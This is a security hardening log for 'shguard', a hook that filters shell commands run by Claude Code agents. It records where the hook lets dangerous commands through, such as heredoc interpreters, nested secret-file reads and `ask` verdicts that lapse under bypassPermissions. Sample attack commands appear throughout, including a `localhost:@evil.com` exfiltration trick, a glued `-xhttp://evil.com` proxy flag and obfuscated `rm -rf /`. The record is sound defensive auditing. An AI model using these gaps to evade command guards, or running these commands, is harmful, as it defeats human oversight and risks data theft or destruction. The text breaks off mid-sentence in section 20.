# shguard migration: accepted behavior deltas

**Cutover complete (2026-09-06).** `block-dangerous.sh` (plus
`blocklist.conf`/`allowlist.conf`) is deleted. `shguard`, invoked directly
from `claude-code/settings.json`'s PreToolUse/Bash hook (inline command
`shguard || exit 2`, `SHGUARD_STRICT_CONFIG=1`, no wrapper script), is now
the sole enforcer.

**0.10.0 (2026-10-31).** shguard was rebuilt upstream; this machine moved
from 0.9.5 to 0.10.0. The hook command, the config schema and the decision
model all changed, so most of the 0.9-specific mechanics below (`[[deny]]`
matchers, `value_flags`, `escalation_floor`, `SHGUARD_STRICT_CONFIG`) are
history. See section 27 at the end.

This file stays as the historical record of every place shguard's behavior
was found not to reproduce `block-dangerous.sh` exactly, per
`claude-code/rules/security.md`'s "a weakened control must be visible, not
silent" requirement, and of how each was resolved or accepted. Written
during the migration plan at
`.claude/plans/https-github-com-tsukasai-shguard-hook-b-stateless-sloth.md`
(step 4; local-only, `.claude/plans/` is gitignored); the numbered gaps below are historical now, not a pending
decision, but keep updating this file if a new gap in shguard's behavior
is found later.

See the "Cutover caveat" section below for a still-open, separate
question: several rows here resolve to shguard's `ask` verdict, which is
not a reliable control once this session runs under `bypassPermissions`
mode. Re-audit that section before making that switch.

Status legend: **gap (permanent)** — not expressible in shguard's current
rule schema, no upstream ask filed; **gap (pending upstream)** — tracked as
a filed issue, closes automatically once fixed; **regression (pending
upstream)** — old behavior was strictly safer, also tracked upstream;
**design change (net improvement)** — behavior differs but isn't a
weakening, documented so it isn't mistaken for a bug later.

## Summary table

| # | Area | Status | Tracking |
|---|------|--------|----------|
| 1 | Malformed-input fail-closed mode | regression (minor) | not filed — see below |
| 2 | curl (localhost-only) / rsync (local-only) | **mostly resolved** — rules live in `config.toml`; residual sub-gaps in #23 | [shguard#48](https://github.com/tsukasaI/shguard/issues/48) fixed |
| 3 | Pipe-to-interpreter beyond curl\|wget→sh | **resolved, doc was stale**: a generic engine floor now `ask`s for any pipeline sink with no decode stage, not just the hardcoded shell list | confirmed live 2026-09-02 against HEAD `a4fbd14`, no issue needed |
| 4 | Heredoc-fed interpreters (`python <<EOF`) | gap (permanent), confirmed live 2026-09-02: heredoc body content isn't scanned at all, reaches bare `allow` | [shguard#424](https://github.com/tsukasaI/shguard/issues/424) filed |
| 5 | ANSI-C `$'...'` raw-string check | gap (permanent) | not expressible |
| 6 | `/dev/tcp` \| `/dev/udp` (command-agnostic) | gap (permanent, partial), confirmed live 2026-09-02: reaches `ask` via unsupported-construct fallback, not an explicit `deny` | [shguard#425](https://github.com/tsukasaI/shguard/issues/425) filed |
| 7 | CREDENTIAL: any-command bare-word match | gap (permanent, partial), confirmed live 2026-09-02: reaches bare `allow`, no ask/deny at all | [shguard#426](https://github.com/tsukasaI/shguard/issues/426) filed |
| 8 | `gh api -X DELETE` chained-value form | gap (permanent, partial) | not expressible |
| 9 | Secret-file readers: extension-suffix / nested paths | **`.env` case resolved**: shguard added a `normalized_basename` target matcher; this repo's 9 secret-read rules now use `{ normalized_basename = ".env" }` instead of `{ prefix = ".env" }, { prefix = "~/.env" }`, confirmed live 2026-09-06 (`cat foo/.env.local` now denies). Bare extension-suffix (`id_rsa.bak`) remains a pre-existing hole, not a regression, and this change doesn't touch it | [shguard#427](https://github.com/tsukasaI/shguard/issues/427) closed |
| 10 | `--no-verify` on non-git commands | gap (permanent, minor) | not expressible |
| 11 | `sudo`/`doas`/`su`/`pkexec`/`run0` privilege escalation | **resolved** — `escalation_floor = "deny"` | [shguard#35](https://github.com/tsukasaI/shguard/issues/35) closed, v0.3.0 |
| 12 | `bash`/`sh`/`zsh`/`dash -c` unwrap-recursion | **superseded**: since shguard #695 the blanket `dotfiles-code-*` interpreter denies also deny every `-c` (kept deliberately, 2026-10-16) | [shguard#695](https://github.com/tsukasaI/shguard/issues/695) fixed via [shguard#697](https://github.com/tsukasaI/shguard/pull/697) |
| 13 | Symlinked config: Bash-write self-protection | **resolved** (ticket bookkeeping still open, fix merged) | [shguard#31](https://github.com/tsukasaI/shguard/issues/31) fixed, v0.3.0 |
| 14 | Command-position variable expansion → Ask | design change (more cautious) | n/a |
| 15 | `git commit -uno` false positive (built-in short-flag clustering) | gap (permanent, minor) | shguard's own documented limitation |
| 16 | dotfiles issue #44 (multi-line `STRICT_CB` bypass) | **closed** by shguard | n/a — confirmed via parity check |
| 17 | `doas`/`su`/`pkexec` payload-shielding (shguard#36) | assessed — not a gap here | [shguard#36](https://github.com/tsukasaI/shguard/issues/36) fixed in v0.3.0 (ticket open — same multi-issue auto-close quirk as #31) |
| 18 | Missing/dangling default config path silently drops all user rules | **resolved** for dangling symlinks; residual gap for a clean absent-file case | [shguard#39](https://github.com/tsukasaI/shguard/issues/39) fixed, v0.3.0 |
| 19 | `except_targets` treats flag values as candidate targets — 55% over-ask on real local curl usage | **resolved** — `value_flags` field | [shguard#48](https://github.com/tsukasaI/shguard/issues/48) fixed |
| 20 | Parser can't parse `2>&1`/for/while/until/function-defs/`$?`/subshells — falls back to blanket `ask`, rule engine never runs | **resolved** | [shguard#75](https://github.com/tsukasaI/shguard/issues/75) fixed |
| 21 | `git grep` bare-command match doesn't cover git subcommand form | **resolved, doc was stale**: `git_strip_global_flags` now resolves `git -C <dir> grep` to the same `grep` subcommand match as bare `git grep` | confirmed live 2026-09-02 against HEAD `a4fbd14`, no issue needed |
| 22 | `git commit -m "$(...)"` (heredoc-style commit messages) now `ask`s instead of `allow`s | **resolved** — no longer the cutover blocker (superseded by #23/#24) | [shguard#146](https://github.com/tsukasaI/shguard/issues/146) fixed |
| 23 | curl userinfo-URL bypass (`localhost:` as userinfo, not port) + rsync bare-relative-path over-block | **userinfo bypass resolved** (`url_host` matcher replaces `exact`/`prefix` in `except_targets`, fable-reviewed 2026-08-24 — pending manual apply, `config.toml` is Claude-edit-blocked); rsync sub-gap still friction only, not fixable from `config.toml` | [shguard#147](https://github.com/tsukasaI/shguard/issues/147) open upstream (P2, real fix path via `url_host` now exists — this repo just needs to apply it); rsync sub-gap not filed |
| 24 | `if`/background job (`&`)/`[[ ]]`/`!` hit the same parse-failure-bypasses-rule-engine path as #20 — #75's fix didn't cover them | **resolved** — confirmed both by the closed ticket and live: zero "unsupported construct" parse failures in the shadow log (`~/.local/share/shguard-shadow/shadow.jsonl`) since the 2026-08-23 `darwin-rebuild switch` onto shguard 0.6.0, vs. 5+ occurrences of "if clause" alone before that switch | [shguard#191](https://github.com/tsukasaI/shguard/issues/191) closed 2026-08-15 |
| 25 | curl glued proxy flag (`-xhttp://evil.com`) bypasses the localhost-only rule entirely | **resolved** — `attached_value_flags = ["x"]` applied | [dotfiles#49](https://github.com/tsukasaI/dotfiles/issues/49) fixed, pending manual close |
| 26 | Caller must wrap the binary to fail closed: PATH-miss/crash yields empty stdout (read as allow); missing/malformed config yielded `ask` not `deny` | **resolved**: config-load half via `SHGUARD_STRICT_CONFIG=1` in `claude-code/settings.json`'s `env` block, making config-load failure `deny`, confirmed live 2026-09-05 on v0.6.4. PATH-miss/crash half via the caller-side wrapper upstream asked for, inline in `settings.json`: the PreToolUse `command` is `shguard || exit 2`, so a missing binary or a crash exits 2 (block) instead of yielding empty stdout | [shguard#440](https://github.com/tsukasaI/shguard/issues/440) closed via [shguard#441](https://github.com/tsukasaI/shguard/pull/441); PATH-miss/crash half not filed, closed in `settings.json` |

## Cutover caveat: `ask` is not a real control under `bypassPermissions`

This doc's "resolved via `ask`" and "gap, reaches `ask`" verdicts assume a
normally-prompting session, where `ask` shows the user a confirmation
dialog. The end goal for this hook is eventually running Claude Code in
`bypassPermissions` mode, and under that mode `ask` cannot be relied on as
a control:

- Confirmed via Claude Code's own docs: `deny` (and hook exit code 2)
  hard-blocks in every permission mode, including `bypassPermissions`.
  `ask` is no longer even a documented `PreToolUse` value in the current
  CLI hooks reference (only `allow`/`deny` are listed there).
- Two real upstream bugs document the ambiguity directly: a `PreToolUse`
  hook returning `ask` once silently caused a matching `permissions.deny`
  rule to be skipped entirely (fixed in Claude Code v2.1.101,
  [anthropics/claude-code#39344](https://github.com/anthropics/claude-code/issues/39344)),
  and separately, an `ask` verdict inside a `bypassPermissions` session did
  show a real prompt but as a side effect permanently disabled bypass mode
  for the rest of that session
  ([anthropics/claude-code#37420](https://github.com/anthropics/claude-code/issues/37420),
  unresolved as of this writing).

Practical effect: every row above whose current status bottoms out at
`ask` (not `deny`) should be treated as **no protection at all** once this
session flips to `bypassPermissions`, not as "downgraded but still
somewhat safe." That currently includes #4 (heredoc), #5 (ANSI-C
raw-string), #7 (CREDENTIAL bare-word), #10 (`--no-verify` on non-git),
and the residual unsupported-construct parser gaps noted under #24
(`${PIPESTATUS[0]}`-style parameter expansion, here-strings `<<<`, some
compound-command nesting). Re-audit this list, and re-verify every `ask`
row still reaches `deny` where it matters, before switching this session's
permission mode to `bypassPermissions`.

**Mitigated as of shguard 0.7.0**: `config.toml` now sets the bare-string
`ask_outcome = "deny"`, which floors every terminal `ask` verdict from this
file's own rules and structural fallbacks to `deny` in every
`permission_mode`, closing the gap above for rows sourced from this
config. It does not close the parser-level gaps themselves (heredoc body
content, ANSI-C raw strings, etc. still reach the fallback path, they just
land on `deny` instead of `ask` once there); those rows above stay real
gaps, just no longer silent ones under `bypassPermissions`.

The rex execution and layout rows (`run`, `split`, `new`, `send`, `send-key`,
`wait`, `zoom`, `focus`, `window new`/`close`, `block close`) are not covered
by that floor: shguard allows them and only `permissions.ask` in
`settings.json` prompts. Under `bypassPermissions` the prompt depends on
Claude Code honouring ask rules in that mode, which its docs say it does but
this setup has not tested. Remove the rows or their
`sandbox.excludedCommands` entries before switching.

## 1. Malformed-input fail-closed mode

`block-dangerous.sh` hard-blocks (exit 2, no override) on malformed JSON,
a non-string `command` field, or any other unhandled parse failure.
shguard's fail-closed path returns `ask` instead — a confirmation dialog a
hurried human can click through, rather than an unconditional block.
Minor, but real: the failure mode went from "cannot proceed" to "can
proceed with one extra click."

## 2. curl (localhost-only) / rsync (local-only)

Not present in `config.toml` at all — deliberately deferred. The old hook
allowed `curl`/`rsync` freely to local targets but asked/blocked for
remote ones; shguard's `[[allow]]` can only downgrade its own structural
`Ask`, never a config-defined `ask`/`deny` match, so a broad-ask + narrow-
allow approximation doesn't work (verified: it would make *every* curl,
including localhost, ask).

**Update: the original blocker (`except_targets` not existing,
[shguard#30](https://github.com/tsukasaI/shguard/issues/30)) is closed
and the primitive works.** But writing the rules with it surfaced a new,
more severe problem: see #19 below — `except_targets` treats flag values
as candidate targets, causing a 55% over-ask rate on real local curl
usage. That was the actual blocker
([shguard#48](https://github.com/tsukasaI/shguard/issues/48)), not #30.

**Mostly resolved.** shguard#48 landed upstream via a new `value_flags`
field (declare which flags take a value; their value is excluded from
the candidate-target set entirely). `config.toml` now carries
`dotfiles-network-curl-remote` / `dotfiles-network-rsync-remote`,
verified live to match `block-dangerous.sh`'s old behavior for the
cases exercised in `tests/shguard-parity-check.sh`: localhost/127.0.0.1/
`[::1]` curl targets allow (including with `-o`/`-X`/`-d`/`-H` and other
value-taking flags), a mixed localhost+remote invocation denies, a
subdomain-spoof (`localhost.evil.com`) denies, local-to-local rsync
(with a `./`/`../`/`~`-prefixed path, including with `--exclude=`)
allows, and remote rsync denies.

**Not exact parity, though** — a fable review (2026-08-06) found two
residual sub-gaps: a userinfo-URL bypass (`curl http://localhost:@evil.com`
allowed when it should deny — a real exfiltration vector, not just
friction), **resolved 2026-08-24 via the `url_host` matcher, see #23
below**, and an rsync over-block on bare relative paths
(`rsync -a src/ dst/` now denies where the old hook allowed it), still
open — neither fixable from a tighter `except_targets` string-match list.
A follow-up fable review (2026-08-24) also found a third, previously
undocumented gap in this same rule area: a glued curl proxy flag
(`-xhttp://evil.com`) bypasses the rule entirely — see #25 below. All are
locked in as `KNOWN_DELTA` (or, once resolved, plain) cases in
`tests/shguard-parity-check.sh` rather than left silently uncovered.

## 3. Pipe-to-interpreter beyond curl\|wget→sh

`block-dangerous.sh` blocks piping *anything* into
`bash|sh|zsh|dash|fish|ksh|python|python3|node|perl|ruby|php` (e.g.
`cat script.sh | bash`, `echo ... | python3`). shguard's `[[pipeline]]`
rule type (which is how this class of shape is matched) is **built-in
only** — the README states pipeline-shape rules aren't user-configurable —
and the built-in blocklist only ships one pipeline rule:
`curl|wget -> sh|bash|zsh`. Any other source piped into an interpreter is
unblocked. No workaround exists within the current schema.

## 4. Heredoc-fed interpreters

`block-dangerous.sh` blocks `python <<EOF ... EOF` (and the same for
node/perl/ruby/php) — a script body fed via heredoc, bypassing argv
inspection. shguard's rule schema has no redirect-input (`<<`) matcher; a
plain `python <<'EOF'` normalizes to what looks like a bare `python`
invocation to the rule engine, which is intentionally allowed (matches
`python script.py`). Blanket-denying `command = "python"` isn't an option
either — it would also block ordinary script execution the old hook always
allowed.

## 5. ANSI-C `$'...'` raw-string check

`block-dangerous.sh` scans the **raw**, unstripped command string for
`$'...'` sequences (deliberately, since quote-stripping would erase them)
to catch obfuscated payloads like `$'\x72\x6d' -rf /`. shguard has no
raw/decoded-content matcher in its rule schema — its normalization
(handled by real parsing rather than regex) already resolves `$'...'`
content before rule matching runs, but there's no way to write a user rule
that inspects the pre-normalization raw text the way the old hook's
special case did.

## 6. `/dev/tcp` / `/dev/udp` (command-agnostic)

`block-dangerous.sh` blocks any command referencing `/dev/tcp` or
`/dev/udp` (bash's pseudo-device network redirection), regardless of which
command it's attached to (`exec 3<>/dev/tcp/host/port`,
`cat < /dev/tcp/host/port`, etc.) — this is bash redirect syntax, not tied
to one command name. `config.toml` has no rule for this at all: a
command-agnostic "target contains /dev/tcp regardless of command" rule
isn't expressible (every `[[deny]]` requires a `command`/`command_prefix`).
A future partial mitigation would be per-command rules for the most likely
carriers (`exec`, `cat`, `echo`, `printf`) but that's not a full port
either — not yet added.

## 7. CREDENTIAL: any-command bare-word match

The old rule matched a bare `secret`/`secrets`/`credential`/`credentials`
word-boundary token on **any command** (`docker secret ls`,
`kubectl get secrets`, and implicitly anything else — `aws secretsmanager
get-secret-value`, `vault kv get secret/foo`, `op item get`, etc.).
shguard rules require a fixed `command`/`command_prefix`, so only the two
concrete examples the old rule's own comment called out
(`docker secret`, `kubectl secret`/`secrets`) are ported
(`dotfiles-credential-docker-secret`, `dotfiles-credential-kubectl-secret`,
`dotfiles-credential-kubectl-secrets`). Any other CLI's secret-manager
subcommands are now unblocked unless they separately trip a different rule
(e.g. a matching secret-file-reader target).

## 8. `gh api -X DELETE` chained-value form

`dotfiles-github-api-delete-upper`/`-lower` catch the separate-token forms
(`-X DELETE`, `--method DELETE`, case variants) via `required_tokens`. They
do **not** catch the chained forms `--method=DELETE` or `-XDELETE`, since
`required_tokens` matches whole argv tokens exactly and `DELETE` isn't a
standalone token in `--method=DELETE`.

## 9. Secret-file readers: extension-suffix / nested paths

`dotfiles-secret-read-{cat,head,tail,less,more,bat,nano,vim,nvim}` port the
same 9 reader commands the old `SECRET_READ_RE` covered, but only for a
subset of target patterns — common bare filenames/prefixes
(`.env*`, `id_rsa`/`id_ed25519`/`id_ecdsa`/`id_dsa`, `kubeconfig`,
`.npmrc`, `.netrc`, `.pgpass`, `.aws/`, `.docker/config.json`,
`.config/gcloud/`). shguard's `targets` matcher only supports `exact`/
`prefix` on the whole argv token, so two classes of pattern from the old
regex are **not** covered:

- Extension-suffix patterns (`*.pem`, `*.key`, `*.p12`, any-extension
  `secret*`/`credential*` files) — there's no suffix/contains matcher.
- **Any directory-prefixed path, for every target, not just the `exact`
  ones.** An earlier version of this note claimed `cat ./nested/dir/.env`
  still matched via the `.env` `prefix` rule — that was wrong, verified
  live: it's `allow`. `prefix` matches from the start of the *token*, and
  `./nested/dir/.env` doesn't start with `.env` — it starts with `./`. So
  `cat ./nested/dir/.env` (a very ordinary way to reference a project
  `.env` file one directory down) is just as uncovered as
  `cat ./nested/dir/id_rsa`. This is a materially bigger gap than
  originally recorded — it's not limited to the `exact`-matched targets.

Checked 2026-10-06 before removing these rules in favor of the sandbox: the
Seatbelt read denylist only enforces literal paths (`~/.aws`, `~/.kube/config`
were denied). Its `**/` glob entries (`**/id_ed25519`, `**/.env*`,
`**/*.pem`, `**/*secret*`) did not stop a Bash read; `~/.ssh/id_ed25519` was
readable. So the rules stay, and `~/.ssh`, `~/.pgpass` and
`~/.config/gcloud` were added to `sandbox.filesystem.denyRead` as literal
paths. A project `.env` is still only covered by these rules.

Update 2026-12-09: those three literal entries, and the other `denyRead`
paths that repeat a `Read(...)` rule, were removed from `denyRead`. The
`Read` rule carries them into the sandbox (Round 4 below has the check).

## 10. `--no-verify` on non-git commands

The old rule (`*--no-verify*`) was a command-agnostic substring match —
any command with `--no-verify` anywhere, not just git. shguard's built-in
`git-no-verify-any-subcommand` only fires for `command = "git"`. A
hypothetical non-git CLI accepting a `--no-verify`-style flag is no longer
caught. Low practical impact (no other tool in this workflow is known to
use that flag), but real.

## 11. `sudo`/`doas`/`su`/`pkexec`/`run0` privilege escalation — resolved via `escalation_floor`

History, for context: `sudo <cmd>` was found to be evaluated by shguard
recursing into `<cmd>`'s own safety rather than matching
`argv[0] = "sudo"` literally — `sudo whoami` → allow, `env sudo ls` →
allow, even though `dotfiles-privilege-sudo` (a plain `command = "sudo"`
deny rule) exists in `config.toml`. The old hook blocked **every** `sudo`
invocation unconditionally, since privilege escalation itself was the
concern, independent of the wrapped command's content. `doas`/`su` were
**not** given this unwrap treatment at the time — the equivalent rules
for those worked exactly as expected on their own.

v0.2.0 (shguard#32) fixed the unwrap-recursion to floor at **Ask** rather
than silently allowing, but a blanket `[[deny]] command = "sudo"` stayed
unreachable — that gap was split into shguard#35 (a floor-strength config
key). Separately, shguard#36 found that `doas`/`su`/`pkexec` had the
*opposite* problem: not unwrapped at all, so a rule targeting the wrapped
command never saw it through them.

**Resolution (v0.3.0, shguard#35's fix covering #36 as well): a single
`escalation_floor` config key.** (Ticket note: #35 is closed; #36's
ticket still shows open — verified via `gh issue view` — but the fix is
confirmed merged and working below, the same multi-issue auto-close
quirk already documented for #31.)

```toml
escalation_floor = "deny"  # default is "ask"; "allow" is rejected at load
```

Verified live: `sudo whoami` and `doas whoami` both now **deny**
outright (not just Ask) with this key set; `escalation_floor = "allow"`
is correctly rejected at config load (fail-closed, no way to disable the
floor). It covers `sudo`, `doas`, `su`, `pkexec`, and `run0` uniformly.

**Important nuance, confirmed live and corrected from an earlier draft
of this entry**: with this repo's full `config.toml` (floor *and* the
`dotfiles-privilege-sudo`/`-su`/`-doas` rules both present), the reported
deny reason for `sudo`/`doas`/`su` is the **rule** matching
("matches blocklist rule \"dotfiles-privilege-sudo\": ..."), not the
floor's own message — because those three rules match unconditionally
on `argv[0]` and so always fire alongside the floor. The floor's own
message ("invoked via pkexec; privilege escalation is gated independent
of...") only surfaces for vectors this repo has **no** rule for
(`pkexec`, `run0` — verified live with `pkexec whoami`) or in a config
that lacks the redundant rules entirely. Net effect is identical either
way (deny), but the earlier claim that the floor's reason always wins
was wrong — worth getting right since it affects how to read shguard's
output when debugging. The three rules genuinely are redundant with the
floor in place (removing them would change nothing for sudo/doas/su
specifically), just not in the way originally described. Kept in
`config.toml` anyway (harmless, and documents intent), rather than
removed.

## 12. `bash`/`sh`/`zsh`/`dash -c` unwrap-recursion (superseded by the blanket denies)

shguard unwraps `<shell> -c '<string>'` and judges the inner command:
`bash -c 'rm -rf /'` → deny via the built-in rm-rf rule, and **user** rules
apply recursively too (`bash -c 'grep foo bar'` → deny via
`dotfiles-tool-policy-grep`).

`config.toml`'s `dotfiles-code-{bash,sh,zsh,dash,ksh,fish,tcsh,csh,ash}`
rules are **blanket** (no `required_flags = ["c"]`). A `-c`-scoped rule
never fires, because recursion takes over the `-c` shape. Bare
`bash script.sh` (a script *file* reference, with no inline content to
recurse into) is a shape recursion does **not** cover, since shguard doesn't
read the referenced file. That shape was silently uncovered until the parity
check caught it (`ba'sh' script.sh` → allow). The blanket rule closes it,
and as a side effect closes dotfiles issue #44 (see #16 below).

**Changed in shguard #695 ([PR #697](https://github.com/tsukasaI/shguard/pull/697)).**
This section used to record `bash -c 'echo hi'` → allow with the blanket rule
present. That was a shguard bug, not a design property:
- The rule 6a/6c recursion returned early and skipped user deny rules on the
  interpreter or `eval`.
- The same entry written as `[[ask]]` still asked, so a deny was weaker than
  an ask.
- The cwd-composition path re-applied the deny only when the hook payload
  carried a cwd.

Since #695 the blanket rule fires on every invocation: `bash -c 'echo hi'` →
deny, matching the old hook's blanket block of every `-c`. This is kept
deliberately (decided 2026-10-16). The rule schema can't express "deny
unless `-c`", and `targets` can't match an arbitrary script path, so a
script-only rule isn't writable. The same applies to `dotfiles-code-eval`.

## 13. Symlinked config: Bash-write self-protection gap — resolved

`claude-code/shguard/config.toml` is deployed via a `setup.sh` symlink to
`~/.config/shguard/config.toml` so the policy stays versioned and
CI-testable (migration plan step 2). shguard's own `self_protection_toml`
matched only the *resolved* path; a Bash write targeting the repo-side
real file directly (`echo ... > claude-code/shguard/config.toml`, `tee`,
`cp`) was caught by neither shguard's self-protection nor
`block-config-edit.sh` (which only gates the Edit/Write tool, not Bash).
Confirmed live during this migration (pre-fix) that a `cp` to that path
from an agent session would succeed. Filed as
[shguard#31](https://github.com/tsukasaI/shguard/issues/31).

**Resolved in v0.3.0.** `src/config.rs`'s self-protection now
canonicalizes the config path and protects both the literal parent
directory and the canonicalized/resolved target's parent directory.
Verified live with a real symlink setup matching this repo's deployment
shape: a `tee` targeting the repo-side real file now correctly denies
(`shguard-self-protect-config-tee-resolved`), same as the symlink path
itself. Note: the GitHub *ticket* for #31 still shows OPEN — its closing
PR referenced multiple issues in one line and GitHub only auto-closed
the first — but the fix is confirmed merged and working; close the
ticket manually with this verification note when convenient. Known
residual limitation (new shguard#44, not blocking): a symlink chain of
2+ hops only gets its first and last hop protected, not any intermediate
hop — irrelevant to this repo's single-hop deployment.

## 14. Command-position variable expansion → Ask (more cautious, not a gap)

`"$HOME/dotfiles/setup.sh" --help` → old hook: allow (no blocklist pattern
matches an unresolvable variable expansion, so it silently falls through).
shguard: **ask** — its structural gate treats an unresolvable command-position
substitution (`$VAR`, `$(...)`, backticks — "which command will run cannot
be determined statically") as needing confirmation, per its own documented
design. Not a config bug, not fixable in `config.toml`, and arguably safer
than the old hook's silent allow — listed here so a future reader doesn't
mistake the extra prompt for a regression.

## 15. `git commit -uno` false positive (shguard's own built-in limitation)

`git commit -uno -m "x"` → old hook: allow (cluster-aware — recognizes
`-u` takes an argument, so the `n`/`o` after it aren't independent short
flags). shguard's **built-in** `git-commit-no-verify-short` rule
(`required_flags = ["n|--no-verify"]`) denies this — its short-flag-cluster
matching reads `-uno` as containing a clustered `-n`, missing that `-u`
takes a value. This is already documented as a known limitation in
shguard's own `rules/blocklist.toml` comment ("Known false-positive edge:
a `-m` message argument starting with `-` and containing `n` may trigger,
same class of imprecision as the dotfiles hook") — not something this
migration introduced or can fix from the user-config side. Not filed as a
new upstream issue since it's already acknowledged upstream.

## 16. dotfiles issue #44 (multi-line `STRICT_CB` bypass) — closed

Not to be confused with shguard's own upstream issue #44 (a different,
unrelated symlink-hop limitation — see #13 above). This is this repo's
own issue tracker.

The migration plan speculated shguard's real AST parsing "likely closes
[this repo's issue #44] as a side effect" and asked to confirm rather
than assume.
Confirmed via the parity check, **after** adding the blanket
`dotfiles-code-{bash,sh,zsh,dash}` rules (#12): `echo setup` + newline +
`bash script.sh` → shguard denies (via `dotfiles-code-bash` matching the
second command), while the live `block-dangerous.sh` still allows it (the
open bug — `STRICT_CB`'s boundary class doesn't treat a bare newline as a
separator). shguard's real parser splits the newline-separated command
list into independent commands and evaluates each, which is exactly the
class of bug `STRICT_CB`'s regex-based boundary matching can't express.
Recorded on the issue itself when this migration reaches cutover.

## 17. `doas`/`su`/`pkexec` payload-shielding (shguard#36) — assessed, not a gap here

Found upstream while fixing #32: `doas`, `su`, and `pkexec` aren't in
shguard's `TRANSPARENT_WRAPPERS` list, so unlike `sudo` they're never
unwrapped at all — a rule targeting the *wrapped* command never sees it
(`doas rm -rf /` → allow, since the `rm` rule only ever sees `argv[0] =
"doas"`, not `rm`). Assessed against this config specifically: **not a
problem here**. `dotfiles-privilege-doas`/`dotfiles-privilege-su` are
blanket `command = "doas"`/`command = "su"` deny rules with no flag/token
constraint — they deny the wrapper itself unconditionally, regardless of
what it wraps, so they never depended on the wrapped command being
visible in the first place. `pkexec` has no rule in `config.toml` at all,
but it's a Linux polkit tool with no equivalent on this macOS machine —
low relevance, not acted on. No config change needed; recorded here so a
future reader checking shguard#36 against this repo doesn't have to
re-derive that it's already covered.

**Update: fixed in v0.3.0 as part of the `escalation_floor` key** (see
#11 above) — `doas`/`su`/`pkexec`/`run0` are now covered by the same
floor mechanism `sudo` is, in addition to this repo's own blanket rules
already covering the assessment above. Belt and suspenders now, not a
live gap either way. (Ticket note: verified via `gh issue view 36` that
the GitHub ticket is still open despite the fix being merged and
verified live — same multi-issue auto-close quirk documented for #31;
not re-derived as a live problem here.)

## 18. Missing/dangling default config path silently drops all user rules

Found via an independent security review (2026-07-21), not by manual
testing during the original port. Verified live: when the resolved
default config path (`~/.config/shguard/config.toml`, no `$SHGUARD_CONFIG`
override) is missing or a dangling symlink, shguard does **not** fail
closed — it silently evaluates against the built-in blocklist only, with
no indication every `dotfiles-*` rule has been dropped:

```
echo '{"tool_name":"Bash","tool_input":{"command":"grep foo bar"},"hook_event_name":"PreToolUse"}' \
  | HOME=/tmp/nonexistent-home shguard
# -> allow ("command cleared all checks") — grep has no built-in rule,
#    only dotfiles-tool-policy-grep, which was silently skipped
```

This is asymmetric with the *explicit*-path case: `SHGUARD_CONFIG=/does/not/exist`
correctly fails closed (`ask`, "refusing to evaluate any command until
this is fixed"). The gap is specifically in the default-path discovery,
not the load-failure handling.

Realistic trigger for this repo's deployment (real file in-repo, symlinked
into `~/.config/shguard/`, migration plan step 2): a repo move/rename, a
partial fresh-machine `setup.sh` run (known-fragile, issue #5), or
accidental deletion of the real file all leave the symlink dangling.
Every user rule not already in the built-in blocklist — `su`/`doas`,
`ssh`, `kill`, secret-file readers, `TOOL_POLICY`, everything — stops
applying, silently.

Filed as [shguard#39](https://github.com/tsukasaI/shguard/issues/39).

**Resolved in v0.3.0, for the realistic trigger — with one residual
gap.** The default-path check now uses `symlink_metadata` (`lstat`)
instead of trusting a plain read error: a dangling symlink or any other
`lstat` failure now correctly fails closed to `ask`, matching the
explicit-`$SHGUARD_CONFIG` behavior — verified live (a dangling symlink
at the resolved config path now returns `ask`, not silent built-in-only
`allow`). This closes the realistic trigger described above (repo
move/rename, partial `setup.sh` run, deleted real file — all produce a
dangling symlink). **Residual gap, not closed by this fix**: a clean
`lstat` `NotFound` (nothing at that path at all, e.g. a genuinely fresh
machine where `setup.sh` hasn't run yet and no symlink exists) still
silently falls back to built-in-only. Narrower than originally recorded,
still real.

## 19. `except_targets` treats flag values as candidate targets — resolved via `value_flags`

**Resolved.** shguard added an opt-in `value_flags` field: declare which
flags take a value (`value_flags = ["o", "w", "m", ...]` for curl) and
that value — separated or `--name=value` attached — is excluded from the
candidate-target set entirely, never checked against `except_targets`.
Verified live against `config.toml`'s final curl/rsync rules (see #2
above and `tests/shguard-parity-check.sh`): the exact 6-of-11 over-ask
cases originally measured now all `allow`. History of the defect, for
context:

Writing the curl-localhost-only / rsync-local-only rules (deferred since
#2 above) surfaced a new, more severe problem than #30 (`except_targets`
not existing) ever was. Measured against 24 real `curl` invocations
mined from ~1 month of session transcripts
(`~/.local/share/claude-logs/logs.db`), using the exact `except_targets`
config from shguard's own README example plus scheme-less anchors:

- 11 of 24 targeted `localhost`/`127.0.0.1` — should always be `allow`.
- **6 of those 11 (55%) instead got `ask`** — every miss caused by a
  value-taking flag (`-o`, `-w`, `--retry-delay`, `-m`, or piped output)
  being evaluated as a candidate target, not the actual URL.
- The identical defect affects `rsync`: a purely local-to-local
  `rsync -a --exclude=".git" ./src/ ./dst/` also asks, since `.git`
  isn't an exempted target either.

This can't be fixed by enumerating more `except_targets` entries — flag
values (filenames, format strings, timeouts, exclude patterns, request
bodies) are unbounded. Filed as
[shguard#48](https://github.com/tsukasaI/shguard/issues/48). **This is
now the actual blocker on curl/rsync rules, not #30** (which is closed
and works correctly for the cases it covers — the primitive itself is
fine, this is a separate target-detection defect). Both commands remain
on `block-dangerous.sh`'s existing logic until #48 lands; shipping
either `[[ask]]` or `[[deny]]` on top of a 55% false-positive rate on
routine local usage would be a regression, not a parity port.

## 20. Parser construct-support gaps mask the entire rule engine — the largest gap found, now resolved

**Resolved.** shguard#75 landed upstream ("feat(gate): model for/while/until,
subshells, function defs, and other issue #75 constructs") and is
verified live against the installed binary: `rm -rf /tmp/x 2>&1` and a
`for`-loop wrapping `rm -rf` — both examples of the 84 real commands the
old hook denied but shguard used to wave through as a dismissible `ask`
— now correctly `deny` via the normal rule engine. Locked in as
permanent regression cases in `tests/shguard-parity-check.sh`.

**Note on the installed binary's version string**: `shguard --version`
reports `0.3.0` even when built from a commit well past that tag (the
fix for this and #48 both landed after the v0.3.0 release tag but
before the flake-pinned commit) — don't trust the version string alone
to judge whether a fix has landed; check the actual pinned commit
against the issue's closing commit instead.

Found via the shadow-log observation period (2026-07-20 to 2026-07-31,
`claude-code/hooks/shguard-shadow.sh`, migration plan step 5): every real
Bash command across all Claude Code sessions on this machine was replayed
live through both `block-dangerous.sh` and shguard. Of 3576 captured
commands, 1083 (30%) hit an "unsupported construct" parse failure in
shguard, on which it returns a blanket `ask` **without ever running its
rule engine** — built-in or `dotfiles-*` rules alike see nothing.

Breakdown of the 1083: redirection kind DuplicateOutput (`2>&1` etc.) = 836,
`for` clause = 73, special parameter expansion (`$?` etc.) = 66, function
